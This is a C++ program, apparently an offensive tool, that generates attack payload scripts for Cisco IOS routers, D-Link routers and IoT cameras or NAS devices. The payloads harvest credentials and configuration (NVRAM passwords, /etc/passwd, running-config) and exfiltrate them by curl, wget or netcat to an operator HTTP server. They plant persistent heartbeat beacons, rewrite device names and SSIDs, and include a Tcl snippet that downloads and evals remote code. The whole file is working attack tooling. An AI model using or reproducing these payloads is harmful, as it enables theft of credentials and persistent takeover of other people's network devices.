/*
 * UNIVERSAL NETWORK PAYLOAD GENERATOR v4.0 (HTTP Protocol)
 *
 * 更新日志:
 * v4.0:
 *   - 将所有TFTP协议替换为HTTP协议
 *   - 保持所有原有功能和菜单结构
 *   - 修改命令格式为HTTP方式
 *   - 更新智能传输代码支持HTTP
 */

#define _CRT_SECURE_NO_WARNINGS
#include <iostream>
#include <fstream>
#include <sstream>
#include <ctime>
#include <windows.h>
#include <string>
#include <vector>
#include <map>
#include <algorithm>
#include <random>

using namespace std;

// ==========================================
// [第一部分] 基础工具 (环境/文件/界面)
// ==========================================

void setupEnvironment() {
    SetConsoleOutputCP(CP_UTF8);
    SetConsoleCP(CP_UTF8);
    CONSOLE_FONT_INFOEX fontInfo;
    fontInfo.cbSize = sizeof(fontInfo);
    if (GetCurrentConsoleFontEx(GetStdHandle(STD_OUTPUT_HANDLE), FALSE, &fontInfo)) {
        wcscpy(fontInfo.FaceName, L"Consolas");
        SetCurrentConsoleFontEx(GetStdHandle(STD_OUTPUT_HANDLE), FALSE, &fontInfo);
    }
}

void setConsoleColor(int color) {
    SetConsoleTextAttribute(GetStdHandle(STD_OUTPUT_HANDLE), color);
}

bool ensureDirectoryExists(const string& path) {
    return CreateDirectoryA(path.c_str(), NULL) != 0 || GetLastError() == ERROR_ALREADY_EXISTS;
}

void replaceAll(string& str, const string& from, const string& to) {
    if (from.empty()) return;
    size_t start_pos = 0;
    while ((start_pos = str.find(from, start_pos)) != string::npos) {
        str.replace(start_pos, from.length(), to);
        start_pos += to.length();
    }
}

bool saveFileToDisk(string filename, string content, string folder) {
    string path = folder + filename;
    ofstream file(path, ios::binary);
    if (file.is_open()) {
        string unixContent = content;
        replaceAll(unixContent, "\r\n", "\n");
        file << unixContent;
        file.close();
        return true;
    }
    return false;
}

bool askYesNo(string question) {
    cout << question << " (y/n): ";
    char c; cin >> c;
    return (c == 'y' || c == 'Y');
}

// --- HTTP版传输代码 (替换TFTP) ---
string getSmartTransferCode() {
    stringstream ss;
    ss << "# --- Smart HTTP Transfer Protocol ---\n";
    ss << "send_file() {\n";
    ss << "  src=\"$1\"; dst=\"$2\"; svr=\"$SERVER_IP\"\n";
    ss << "  port=\"$SERVER_PORT\"\n";
    ss << "  # 1. Try cURL\n";
    ss << "  if command -v curl >/dev/null 2>&1; then\n";
    ss << "    if curl -s -X POST --data-binary \"@$src\" \"http://$svr:$port/upload?filename=$dst\" >/dev/null; then return 0; fi\n";
    ss << "  fi\n";
    ss << "  # 2. Try wget (HTTP POST fallback)\n";
    ss << "  if command -v wget >/dev/null 2>&1; then\n";
    ss << "    if wget -q --post-file=\"$src\" \"http://$svr:$port/upload?filename=$dst\" --header=\"Content-Type: application/octet-stream\"; then return 0; fi\n";
    ss << "  fi\n";
    ss << "  # 3. Try netcat\n";
    ss << "  if command -v nc >/dev/null 2>&1; then\n";
    ss << "    content_length=$(wc -c < \"$src\")\n";
    ss << "    {\n";
    ss << "      echo \"POST /upload?filename=$dst HTTP/1.0\"\n";
    ss << "      echo \"Host: $svr:$port\"\n";
    ss << "      echo \"Content-Type: application/octet-stream\"\n";
    ss << "      echo \"Content-Length: $content_length\"\n";
    ss << "      echo \"\"\n";
    ss << "      cat \"$src\"\n";
    ss << "    } | nc $svr $port >/dev/null 2>&1\n";
    ss << "    return 0\n";
    ss << "  fi\n";
    ss << "  return 1\n";
    ss << "}\n";
    ss << "# -----------------------------\n";
    return ss.str();
}

// --- HTTP下载函数 ---
string getHttpDownloadCode() {
    stringstream ss;
    ss << "# --- HTTP Download Function ---\n";
    ss << "http_get() {\n";
    ss << "  url=\"$1\"; output=\"$2\"\n";
    ss << "  # 1. Try wget\n";
    ss << "  if command -v wget >/dev/null 2>&1; then\n";
    ss << "    wget -q -O \"$output\" \"$url\" 2>/dev/null && return 0\n";
    ss << "  fi\n";
    ss << "  # 2. Try curl\n";
    ss << "  if command -v curl >/dev/null 2>&1; then\n";
    ss << "    curl -s -o \"$output\" \"$url\" 2>/dev/null && return 0\n";
    ss << "  fi\n";
    ss << "  return 1\n";
    ss << "}\n";
    ss << "# -----------------------------\n";
    return ss.str();
}

// ==========================================
// [第二部分] CISCO IOS 模块 (HTTP版)
// ==========================================

class CiscoGenerator {
private:
    string serverIP;
    int serverPort;
public:
    CiscoGenerator(const string& server, int port = 8080) : serverIP(server), serverPort(port) {}

    string generateHeader(const string& title) {
        stringstream ss;
        ss << "# TARGET: Cisco IOS Router\n# TITLE: " << title << "\n";
        ss << "# HTTP Server: " << serverIP << ":" << serverPort << "\n";
        ss << "set serverIP \"" << serverIP << "\"\n";
        ss << "set serverPort \"" << serverPort << "\"\n";
        ss << "set httpServer \"http://$serverIP:$serverPort\"\n\n";
        return ss.str();
    }

    string getInfoBlock(string suffix) {
        stringstream tcl;
        tcl << "  puts \"\\[*] Collecting Info ($suffix)...\"\n";
        tcl << "  set ts [clock seconds]\n";
        vector<string> cmds = { "show version", "show ip interface brief", "show running-config" };

        // HTTP方式收集信息
        tcl << "  set data \"\"\n";
        tcl << "  foreach cmd [list " << "\"show version\" \"show ip interface brief\" \"show running-config\"" << "] {\n";
        tcl << "    catch {exec $cmd} output\n";
        tcl << "    append data \"=== $cmd ===\\n$output\\n\\n\"\n";
        tcl << "    after 500\n";
        tcl << "  }\n";

        tcl << "  # Send via HTTP POST\n";
        tcl << "  if {[catch {\n";
        tcl << "    set sock [socket $serverIP $serverPort]\n";
        tcl << "    fconfigure $sock -translation binary\n";
        tcl << "    puts $sock \"POST /upload?filename=cisco_info_" << suffix << "_$ts.txt HTTP/1.0\"\n";
        tcl << "    puts $sock \"Host: $serverIP:$serverPort\"\n";
        tcl << "    puts $sock \"Content-Type: text/plain\"\n";
        tcl << "    puts $sock \"Content-Length: [string length $data]\"\n";
        tcl << "    puts $sock \"\"\n";
        tcl << "    puts -nonewline $sock $data\n";
        tcl << "    set response [read $sock]\n";
        tcl << "    close $sock\n";
        tcl << "    puts \"  Info sent to server\"\n";
        tcl << "  } error]} {\n";
        tcl << "    puts \"  HTTP upload failed: $error\"\n";
        tcl << "  }\n";
        return tcl.str();
    }

    string getConfigBlock(int type) {
        stringstream tcl;
        tcl << "  puts \"\\[*] Injecting Config...\"\n";
        tcl << "  set c [list]\n";
        if (type == 1) { // Interface
            tcl << "  lappend c \"interface FastEthernet1/0\"\n";
            tcl << "  lappend c \"ip address 192.168.43.10 255.255.255.0\"\n";
            tcl << "  lappend c \"no shutdown\"\n";
        }
        else { // Banner
            tcl << "  lappend c \"hostname PWNED-ROUTER\"\n";
            tcl << "  lappend c \"banner motd # AUTHORIZED PERSONNEL ONLY #\"\n";
        }
        tcl << "  lappend c \"end\"\n";
        tcl << "  catch {eval ios_config $c}\n";
        return tcl.str();
    }

    string getHeartbeatBlock() {
        stringstream tcl;
        tcl << "\n# --- HTTP HEARTBEAT MONITOR ---\n";
        tcl << "proc http_heartbeat {server port} {\n";
        tcl << "  puts \"\\[!] Starting HTTP Heartbeat (Ctrl+C to stop)...\"\n";
        tcl << "  while {1} {\n";
        tcl << "    set ts [clock seconds]\n";
        tcl << "    puts \"    Sending HB at $ts\"\n";
        tcl << "    if {[catch {\n";
        tcl << "      set sock [socket $server $port]\n";
        tcl << "      fconfigure $sock -buffering line\n";
        tcl << "      puts $sock \"GET /heartbeat HTTP/1.0\"\n";
        tcl << "      puts $sock \"Host: $server:$port\"\n";
        tcl << "      puts $sock \"\"\n";
        tcl << "      set response [read $sock]\n";
        tcl << "      close $sock\n";
        tcl << "      if {[string first \"200 OK\" $response] != -1} {\n";
        tcl << "        puts \"    Heartbeat OK\"\n";
        tcl << "      } else {\n";
        tcl << "        puts \"    Heartbeat failed\"\n";
        tcl << "      }\n";
        tcl << "    } error]} {\n";
        tcl << "      puts \"    Heartbeat error: $error\"\n";
        tcl << "    }\n";
        tcl << "    after 20000\n";
        tcl << "  }\n";
        tcl << "}\n";
        tcl << "http_heartbeat $serverIP $serverPort\n";
        return tcl.str();
    }

    string getHttpDownloadCommand() {
        stringstream ss;
        ss << "# --- HTTP Download Commands for Cisco ---\n";
        ss << "# To download file from HTTP server:\n";
        ss << "#   copy http://" << serverIP << ":" << serverPort << "/filename flash:\n";
        ss << "# \n";
        ss << "# To execute TCL script directly:\n";
        ss << "#   Method 1: Download then execute\n";
        ss << "#     copy http://" << serverIP << ":" << serverPort << "/filename.tcl flash:\n";
        ss << "#     tclsh flash:filename.tcl\n";
        ss << "# \n";
        ss << "#   Method 2: Direct execution (if script supports it)\n";
        ss << "#     tclsh\n";
        ss << "#     set s [socket \"" << serverIP << "\" " << serverPort << "]\n";
        ss << "#     puts $s \"GET /direct_exec.tcl HTTP/1.0\\r\\nHost: " << serverIP << ":" << serverPort << "\\r\\n\\r\\n\"\n";
        ss << "#     flush $s\n";
        ss << "#     set r [read $s]; close $s\n";
        ss << "#     set i [string first \"\\r\\n\\r\\n\" $r]\n";
        ss << "#     if {$i != -1} { set c [string range $r [expr {$i + 4}] end]; eval $c }\n";
        ss << "#     exit\n";
        return ss.str();
    }
};

// ==========================================
// [第三部分] D-LINK 路由器模块 (HTTP版)
// ==========================================

class DLinkGenerator {
private:
    string serverIP;
    int serverPort;
public:
    DLinkGenerator(const string& server, int port = 8080) : serverIP(server), serverPort(port) {}

    string generatePayload(int type, bool heartbeat) {
        stringstream sh;
        sh << "#!/bin/sh\n# Target: D-Link DIR Series\n";
        sh << "SERVER_IP=\"" << serverIP << "\"\n";
        sh << "SERVER_PORT=\"" << serverPort << "\"\n";
        sh << getSmartTransferCode();
        sh << getHttpDownloadCode();

        if (type == 1) { // Info
            sh << "do_info() {\n";
            sh << "  F=\"/tmp/dlink_info_$(date +%s).txt\"\n";
            sh << "  echo \"=== NVRAM ===\" > $F\n";
            sh << "  nvram show | grep -E 'ssid|pass|user|ipaddr' >> $F\n";
            sh << "  echo \"=== SYS ===\" >> $F; uname -a >> $F\n";
            sh << "  # Send via HTTP\n";
            sh << "  curl -s -X POST --data-binary \"@$F\" \"http://$SERVER_IP:$SERVER_PORT/upload?filename=dlink_info.txt\"\n";
            sh << "  rm -f $F\n}\ndo_info\n";
        }
        else if (type == 2) { // SSID
            sh << "nvram set wl0_ssid 'DLink_HACKED'; nvram commit\n";
            sh << "killall httpd; httpd &\n";
        }

        if (heartbeat) {
            sh << "\nwhile true; do\n";
            sh << "  TS=$(date +%s)\n";
            sh << "  HB_FILE=\"/tmp/hb_${TS}.txt\"\n";
            sh << "  echo \"Heartbeat at $(date) from D-Link\" > $HB_FILE\n";
            sh << "  # Send heartbeat via HTTP\n";
            sh << "  if command -v curl >/dev/null 2>&1; then\n";
            sh << "    curl -s -X POST --data-binary \"@$HB_FILE\" \"http://$SERVER_IP:$SERVER_PORT/upload?filename=dlink_hb_${TS}.txt\"\n";
            sh << "  elif command -v wget >/dev/null 2>&1; then\n";
            sh << "    wget -q --post-file=\"$HB_FILE\" \"http://$SERVER_IP:$SERVER_PORT/upload?filename=dlink_hb_${TS}.txt\" \\\n";
            sh << "      --header=\"Content-Type: text/plain\"\n";
            sh << "  fi\n";
            sh << "  rm -f $HB_FILE\n";
            sh << "  sleep 20\n";
            sh << "done\n";
        }
        return sh.str();
    }
};

// ==========================================
// [第四部分] IOT/EDGE 模块 (HTTP版)
// ==========================================

enum DeviceType { DEV_UNKNOWN = 0, DEV_HIKVISION, DEV_DLINK_CAM, DEV_NUUO, DEV_NAS, DEV_ROUTER };

struct DeviceInfo {
    string name;
    DeviceType type;
    vector<string> cmds;
};

// 恢复完整的设备数据库
map<string, DeviceInfo> iotDatabase = {
    {"hikvision", {"Hikvision Camera", DEV_HIKVISION,
        {"cat /proc/version", "ifconfig", "cat /etc/hostname", "ps aux", "df -h", "netstat -tln"}}},
    {"dlink-dcs", {"D-Link DCS Camera", DEV_DLINK_CAM,
        {"uname -a", "ifconfig", "cat /proc/cpuinfo", "df -h", "netstat -na"}}},
    {"nuuo", {"NUUO Camera", DEV_NUUO,
        {"cat /etc/version", "ifconfig", "netstat -tln", "top -n 1 -b"}}},
    {"dlink-nas", {"D-Link NAS Server", DEV_NAS,
        {"uname -a", "ifconfig -a", "cat /etc/passwd", "mount", "ps -ef"}}},
    {"router", {"Generic Router", DEV_ROUTER,
        {"uname -a", "ifconfig", "netstat -rn", "ps", "cat /proc/version"}}}
};

// 恢复特定型号映射
map<string, string> specificModels = {
    {"Hikvision Camera", "hikvision"},
    {"D-Link DCS-930L", "dlink-dcs"},
    {"D-Link DCS-2530L", "dlink-dcs"},
    {"NUUO Camera", "nuuo"},
    {"D-Link NAS Series", "dlink-nas"},
    {"Cisco RV320/RV325", "router"},
    {"TP-Link Archer", "router"}
};

class IoTGenerator {
private:
    string serverIP;
    int serverPort;
    string sessionID;

public:
    IoTGenerator(const string& server, int port = 8080) : serverIP(server), serverPort(port) {
        random_device rd; mt19937 gen(rd());
        uniform_int_distribution<> dis(1000, 9999);
        sessionID = "SESS" + to_string(dis(gen));
    }

    string getSessionID() { return sessionID; }

    string generatePayload(string key, bool minimal) {
        DeviceInfo info = iotDatabase[key];
        stringstream sh;
        sh << "#!/bin/sh\n";
        sh << "# Target: " << info.name << "\n";
        sh << "# Session: " << sessionID << "\n";
        sh << "# HTTP Server: " << serverIP << ":" << serverPort << "\n";
        sh << "SERVER_IP=\"" << serverIP << "\"\n";
        sh << "SERVER_PORT=\"" << serverPort << "\"\n";
        sh << "ID=\"" << sessionID << "\"\n";
        sh << getSmartTransferCode();
        sh << getHttpDownloadCode();

        // 完整版包含详细信息收集逻辑
        if (!minimal) {
            sh << "collect_full() {\n";
            sh << "  F=\"/tmp/info_${ID}.txt\"\n";
            sh << "  echo \"=== DEVICE REPORT ===\" > $F\n";
            sh << "  echo \"Model: " << info.name << "\" >> $F\n";
            sh << "  echo \"HTTP Server: $SERVER_IP:$SERVER_PORT\" >> $F\n";
            sh << "  echo \"Session ID: $ID\" >> $F\n";
            sh << "  echo \"Timestamp: $(date)\" >> $F\n";
            for (const auto& cmd : info.cmds) {
                sh << "  echo \"\\n--- " << cmd << " ---\" >> $F\n";
                sh << "  " << cmd << " >> $F 2>&1\n";
            }
            sh << "  # Send via HTTP POST\n";
            sh << "  if command -v curl >/dev/null 2>&1; then\n";
            sh << "    curl -s -X POST --data-binary \"@$F\" \\\n";
            sh << "      \"http://$SERVER_IP:$SERVER_PORT/upload?filename=iot_report_${ID}_full.txt\"\n";
            sh << "  elif command -v wget >/dev/null 2>&1; then\n";
            sh << "    wget -q --post-file=\"$F\" \\\n";
            sh << "      \"http://$SERVER_IP:$SERVER_PORT/upload?filename=iot_report_${ID}_full.txt\" \\\n";
            sh << "      --header=\"Content-Type: text/plain\"\n";
            sh << "  else\n";
            sh << "    # Fallback to netcat\n";
            sh << "    content_length=$(wc -c < \"$F\")\n";
            sh << "    {\n";
            sh << "      echo \"POST /upload?filename=iot_report_${ID}_full.txt HTTP/1.0\"\n";
            sh << "      echo \"Host: $SERVER_IP:$SERVER_PORT\"\n";
            sh << "      echo \"Content-Type: text/plain\"\n";
            sh << "      echo \"Content-Length: $content_length\"\n";
            sh << "      echo \"\"\n";
            sh << "      cat \"$F\"\n";
            sh << "    } | nc $SERVER_IP $SERVER_PORT 2>/dev/null\n";
            sh << "  fi\n";
            sh << "  rm -f $F\n";
            sh << "}\ncollect_full\n";
        }

        // HTTP心跳逻辑
        sh << "echo \"[+] Starting HTTP Heartbeat Loop...\"\n";
        sh << "while true; do\n";
        sh << "  TS=$(date +%s)\n";
        sh << "  HB_FILE=\"/tmp/hb_${TS}.txt\"\n";
        sh << "  echo \"HTTP Heartbeat $ID at $(date)\" > $HB_FILE\n";
        sh << "  echo \"Server: http://$SERVER_IP:$SERVER_PORT\" >> $HB_FILE\n";
        sh << "  uptime >> $HB_FILE\n";
        sh << "  # Send heartbeat via HTTP\n";
        sh << "  if command -v curl >/dev/null 2>&1; then\n";
        sh << "    curl -s -X POST --data-binary \"@$HB_FILE\" \\\n";
        sh << "      \"http://$SERVER_IP:$SERVER_PORT/upload?filename=iot_hb_${ID}_${TS}.txt\"\n";
        sh << "  elif command -v wget >/dev/null 2>&1; then\n";
        sh << "    wget -q --post-file=\"$HB_FILE\" \\\n";
        sh << "      \"http://$SERVER_IP:$SERVER_PORT/upload?filename=iot_hb_${ID}_${TS}.txt\" \\\n";
        sh << "      --header=\"Content-Type: text/plain\"\n";
        sh << "  else\n";
        sh << "    # Fallback to netcat\n";
        sh << "    content_length=$(wc -c < \"$HB_FILE\")\n";
        sh << "    {\n";
        sh << "      echo \"POST /upload?filename=iot_hb_${ID}_${TS}.txt HTTP/1.0\"\n";
        sh << "      echo \"Host: $SERVER_IP:$SERVER_PORT\"\n";
        sh << "      echo \"Content-Type: text/plain\"\n";
        sh << "      echo \"Content-Length: $content_length\"\n";
        sh << "      echo \"\"\n";
        sh << "      cat \"$HB_FILE\"\n";
        sh << "    } | nc $SERVER_IP $SERVER_PORT 2>/dev/null\n";
        sh << "  fi\n";
        sh << "  rm -f $HB_FILE\n";
        sh << "  sleep 20\n";
        sh << "done\n";

        return sh.str();
    }
};

// ==========================================
// [第五部分] 菜单与流程逻辑
// ==========================================

void runCiscoMenu(string ip, int port) {
    CiscoGenerator gen(ip, port);
    string dir = "C:\\Payloads\\Cisco\\"; ensureDirectoryExists(dir);

    while (true) {
        system("cls");
        setConsoleColor(11); cout << "[ CISCO IOS MODULE - HTTP Protocol ]\n" << string(40, '=') << endl; setConsoleColor(7);
        cout << "Server: http://" << ip << ":" << port << "\n\n";
        cout << "1. Info Collection Only\n";
        cout << "2. Config Injection Only\n";
        cout << "3. Combined (Info + Config)\n";
        cout << "4. Show HTTP Commands\n";
        cout << "5. Return to Main Menu\n";
        cout << "Select: "; int c; cin >> c;
        if (c == 5) break;

        if (c == 4) {
            cout << "\n" << gen.getHttpDownloadCommand() << endl;
            cout << "\nPress ENTER..."; cin.ignore(); cin.get();
            continue;
        }

        // 针对Cisco的所有选项都单独询问心跳
        bool hb = askYesNo("Add persistent HTTP heartbeat monitoring?");

        string payload = gen.generateHeader("GENERATED_PAYLOAD");
        string fname_suffix = "";

        if (c == 1 || c == 3) {
            payload += gen.getInfoBlock("PRE_CONFIG");
            fname_suffix += "_info";
        }
        if (c == 2 || c == 3) {
            cout << "  Config Type: [1] Interface IP  [2] Banner/Host: "; int t; cin >> t;
            payload += gen.getConfigBlock(t);
            fname_suffix += "_conf";
            if (c == 3) payload += gen.getInfoBlock("POST_CONFIG");
        }

        if (hb) {
            payload += gen.getHeartbeatBlock();
            fname_suffix += "_hb";
        }

        string fname = "cisco" + fname_suffix + ".tcl";
        saveFileToDisk(fname, payload, dir);
        setConsoleColor(10);
        cout << "\n[+] Saved: " << dir << fname << endl;
        cout << "[i] HTTP Server: http://" << ip << ":" << port << endl;
        cout << "[i] Download: copy http://" << ip << ":" << port << "/" << fname << " flash:\n";
        cout << "[i] Execute: tclsh flash:" << fname << endl;
        setConsoleColor(7);
        cout << "\nPress ENTER..."; cin.ignore(); cin.get();
    }
}

void runIoTMenu(string ip, int port) {
    IoTGenerator gen(ip, port);
    string dir = "C:\\Payloads\\IoT\\"; ensureDirectoryExists(dir);

    while (true) {
        system("cls");
        setConsoleColor(14); cout << "[ IoT / EDGE DEVICE MODULE - HTTP Protocol ]\n" << string(40, '=') << endl; setConsoleColor(7);
        cout << "HTTP Server: http://" << ip << ":" << port << "\n\n";

        // 恢复完整的设备列表
        int idx = 1;
        vector<string> keys;
        for (auto const& [key, val] : iotDatabase) {
            cout << idx++ << ". " << val.name << endl;
            keys.push_back(key);
        }
        cout << idx++ << ". Select Specific Model (From List)\n";
        cout << idx << ". Return to Main Menu\n";

        cout << "Select: "; int c; cin >> c;
        if (c == idx) break;

        string targetKey;
        if (c == idx - 1) { // Specific Models
            cout << "\n[ Specific Models ]\n";
            int mIdx = 1;
            vector<string> mKeys;
            for (auto const& [model, refKey] : specificModels) {
                cout << mIdx++ << ". " << model << endl;
                mKeys.push_back(refKey);
            }
            cout << "Select Model: "; int mc; cin >> mc;
            if (mc > 0 && mc <= mKeys.size()) targetKey = mKeys[mc - 1];
            else continue;
        }
        else if (c > 0 && c <= keys.size()) {
            targetKey = keys[c - 1];
        }
        else continue;

        // 恢复 Full/Minimal 选项
        cout << "\nPayload Options for [" << iotDatabase[targetKey].name << "]:\n";
        cout << "1. Full Payload (Sys Info + Heartbeat)\n";
        cout << "2. Minimal Heartbeat (Stealthier)\n";
        cout << "Select: "; int type; cin >> type;

        string payload = gen.generatePayload(targetKey, (type == 2));
        string fname = "iot_" + targetKey + "_" + (type == 2 ? "min" : "full") + ".sh";

        saveFileToDisk(fname, payload, dir);
        setConsoleColor(10);
        cout << "\n[+] Saved: " << dir << fname << endl;
        cout << "[+] Session ID: " << gen.getSessionID() << endl;
        cout << "[+] HTTP Server: http://" << ip << ":" << port << endl;
        cout << "[i] Upload method: HTTP POST to /upload endpoint\n";
        cout << "[i] Run: chmod +x " << fname << "; ./" << fname << " &" << endl;
        setConsoleColor(7);
        cout << "\nPress ENTER..."; cin.ignore(); cin.get();
    }
}

void runDLinkMenu(string ip, int port) {
    DLinkGenerator gen(ip, port);
    string dir = "C:\\Payloads\\DLink\\"; ensureDirectoryExists(dir);

    system("cls");
    setConsoleColor(13); cout << "[ D-LINK ROUTER MODULE - HTTP Protocol ]\n" << string(40, '=') << endl; setConsoleColor(7);
    cout << "HTTP Server: http://" << ip << ":" << port << "\n\n";
    cout << "1. Info Harvest\n";
    cout << "2. Modify SSID\n";
    cout << "3. Back\n";
    cout << "Select: "; int c; cin >> c;
    if (c == 3) return;

    bool hb = askYesNo("Add persistent HTTP heartbeat?");
    string payload = gen.generatePayload(c, hb);
    saveFileToDisk("dlink_exploit.sh", payload, dir);
    cout << "\n[+] Saved to " << dir << endl;
    cout << "[i] HTTP Server: http://" << ip << ":" << port << endl;
    cout << "Press ENTER..."; cin.ignore(); cin.get();
}

int main() {
    setupEnvironment();
    ensureDirectoryExists("C:\\Payloads\\");
    string serverIP = "192.168.43.136";
    int serverPort = 8080;  // HTTP端口

    while (true) {
        system("cls");
        setConsoleColor(11);
        cout << "=============================================\n";
        cout << "   UNIVERSAL PAYLOAD GENERATOR v4.0 (HTTP)\n";
        cout << "   [ Cisco IOS | D-Link | IoT Edge ]\n";
        cout << "=============================================\n";
        setConsoleColor(7);
        cout << "Current HTTP Server: " << serverIP << ":" << serverPort << "\n\n";

        cout << "1. Cisco IOS Module (Router/Switch)\n";
        cout << "2. IoT / Edge Device Module (Cam/NAS)\n";
        cout << "3. D-Link Router Module (DIR Series)\n";
        cout << "4. Settings: Change Server IP/Port\n";
        cout << "5. Exit\n";
        cout << "\nSelect: ";

        int choice; cin >> choice;
        if (choice == 5) break;
        if (choice == 4) {
            cout << "New IP: "; cin >> serverIP;
            cout << "New Port (default 8080): ";
            string portStr; cin >> portStr;
            if (!portStr.empty()) serverPort = stoi(portStr);
            continue;
        }

        if (choice == 1) runCiscoMenu(serverIP, serverPort);
        else if (choice == 2) runIoTMenu(serverIP, serverPort);
        else if (choice == 3) runDLinkMenu(serverIP, serverPort);
    }
    return 0;
}